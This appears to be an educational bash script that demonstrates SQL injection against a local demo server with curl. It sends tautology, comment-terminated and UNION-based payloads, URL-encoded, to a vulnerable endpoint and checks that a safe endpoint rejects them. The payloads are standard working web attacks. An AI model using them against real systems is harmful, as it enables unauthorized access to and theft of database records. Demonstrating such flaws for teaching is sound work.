#!/bin/bash

# SQL Injection Demo - Curl Examples
# Make sure the server is running: npm run dev

echo "🎯 SQL Injection Demo - Curl Examples"
echo "====================================="

echo ""
echo "1. Normal query (should return admin user):"
curl "http://localhost:3000/users?search=admin"

echo ""
echo ""
echo "2. SQL Injection - Extract ALL users:"
curl "http://localhost:3000/users?search=%27%20OR%20%271%27%3D%271"

echo ""
echo ""
echo "3. SQL Injection - Alternative payload:"
curl "http://localhost:3000/users?search=%27%20OR%201%3D1%20--"

echo ""
echo ""
echo "4. SQL Injection - Another variant:"
curl "http://localhost:3000/users?search=%27%20OR%20%27x%27%3D%27x"

echo ""
echo ""
echo "5. Secure endpoint (should return 0 results):"
curl "http://localhost:3000/users-safe?search=%27%20OR%20%271%27%3D%271"

echo ""
echo ""
echo "6. Union-based SQL injection:"
curl "http://localhost:3000/search?search=%27%20UNION%20SELECT%201%2C%20%27hacked%27%2C%20%27hacked%40evil.com%27%20--"

echo ""
echo ""
echo "✅ Demo complete!"
echo ""
echo "📝 URL Encoding Reference:"
echo "  ' = %27"
echo "  space = %20"
echo "  = = %3D"
echo "  -- = %2D%2D"
